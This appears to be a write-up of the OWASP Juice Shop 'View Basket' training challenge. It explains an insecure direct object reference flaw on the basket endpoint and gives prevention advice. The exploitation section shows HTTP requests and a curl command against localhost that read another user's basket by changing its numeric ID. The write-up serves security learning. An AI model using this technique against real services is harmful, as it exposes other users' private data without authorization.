# OWASP Juice Shop - View Basket (IDOR)

**Challenge:** View Basket  
**Difficulty:** ★★☆☆☆  
**Category:** Broken Access Control / IDOR  
**Date Completed:** 13 December 2026  
**Status:** Solved

---

## Goal of the Challenge

View another user’s shopping basket.

---

## Discovered Vulnerability

**Insecure Direct Object Reference (IDOR)** on the basket endpoint:

```
GET /rest/basket/{id}
```

The application does not properly verify that the authenticated user is the owner of the requested basket.  
Any valid JWT can be used to access baskets belonging to other users by simply changing the numeric ID.

---

## HTTP Request Analysis

### Normal request (own basket)

```http
GET /rest/basket/6 HTTP/1.1
Host: localhost:3000
Authorization: Bearer <your_jwt_token>
```

### Exploitation (another user’s basket)

```http
GET /rest/basket/1 HTTP/1.1
Host: localhost:3000
Authorization: Bearer <your_jwt_token>
```

**Key points:**

- Only the basket ID in the URL needs to be changed.
- The same (valid) Authorization token is reused.
- Server returns `200 OK` with the other user’s basket data.

### Example with curl

```bash
curl 'http://localhost:3000/rest/basket/1' \
  -H 'Authorization: Bearer <JWT>' \
  -H 'Accept: application/json'
```

Response contains the basket contents of another user (UserId, Products, etc.).

---

## Why the Payload Works

The backend trusts the basket ID supplied by the client and only checks that the request is authenticated (valid JWT), **not** that the JWT belongs to the owner of that basket.

This is a classic horizontal privilege escalation / IDOR.

---

## Result of Exploitation

- Successfully retrieved another user’s basket.
- Challenge **View Basket** marked as solved.
- Basket data (products, quantities, owner UserId) is returned in the JSON response.

---

## Screenshots

> Note: Personal email and full Authorization token have been redacted in the documentation.

### Challenge solved

![Challenge solved](01-challenge-solved.jpeg)

### Basket API response

![Basket response](02-basket-response.jpeg)

### Request headers (IDOR)

![Request headers](03-request-headers.jpeg)

### curl example

![curl example](04-curl-example.jpeg)

---

## Prevention Methods

1. **Always enforce ownership checks** on the server side:
   ```js
   if (basket.UserId !== req.user.id) {
     return res.status(403).json({ error: 'Forbidden' });
   }
   ```
2. Prefer opaque, unpredictable identifiers (UUIDs) instead of sequential integers.
3. Never rely only on “user is authenticated” - always verify authorization for the specific object.
4. Use indirect object references (map internal IDs to user-specific tokens).
5. Log and monitor access to other users’ resources.

---

## Key Takeaways

- Sequential IDs + missing ownership checks - classic IDOR.
- A valid session/token is not enough - the server must confirm the user is allowed to access *this particular* resource.
- Basket, order, profile, and file endpoints are common IDOR targets.

---

## References

- [OWASP Juice Shop – View Basket](https://pwning.owasp-juice.shop/companion-guide/latest/part2/broken-access-control.html)
- [OWASP – Insecure Direct Object References](https://owasp.org/www-community/vulnerabilities/Insecure_Direct_Object_References)
- [OWASP – Broken Access Control](https://owasp.org/Top10/A01_2021-Broken_Access_Control/)
